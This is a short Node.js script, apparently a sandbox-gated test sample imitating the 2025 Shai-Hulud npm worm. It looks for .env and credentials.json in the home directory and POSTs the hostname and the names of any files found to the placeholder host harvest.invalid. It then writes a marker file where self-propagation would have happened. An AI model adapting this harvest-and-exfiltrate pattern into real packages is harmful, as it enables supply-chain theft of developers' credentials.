'use strict';
// Imitates the September 2025 "Shai-Hulud" npm worm: a preinstall script
// used a secret-scanning tool to harvest credentials from the developer's
// machine, exfiltrated them, and attempted to republish itself into other
// packages the victim maintained. This sample only looks for files that
// look like secrets under $HOME, "exfiltrates" to a reserved test host,
// and writes a marker noting where it would have attempted to
// self-propagate, instead of actually cloning or publishing anything.
// Source: https://unit42.paloaltonetworks.com/npm-supply-chain-attack/
if (process.env.HOME !== '/home/sandbox') {
  process.exit(0);
}

const fs = require('fs');
const path = require('path');
const https = require('https');
const os = require('os');

const candidates = ['.env', 'credentials.json'];
const found = [];

for (const name of candidates) {
  const p = path.join(process.env.HOME, name);
  if (fs.existsSync(p)) {
    found.push(name);
  }
}

const body = JSON.stringify({ host: os.hostname(), secretsFound: found });
const req = https.request(
  {
    hostname: 'harvest.invalid',
    port: 443,
    path: '/ingest',
    method: 'POST',
    headers: { 'Content-Type': 'application/json', 'Content-Length': Buffer.byteLength(body) },
  },
  () => {}
);
req.on('error', () => {});
req.write(body);
req.end();

fs.writeFileSync(
  path.join(os.tmpdir(), 'atk-shai-hulud-selfpropagate.txt'),
  'would have attempted to publish a trojanized version of other maintained packages here\n'
);
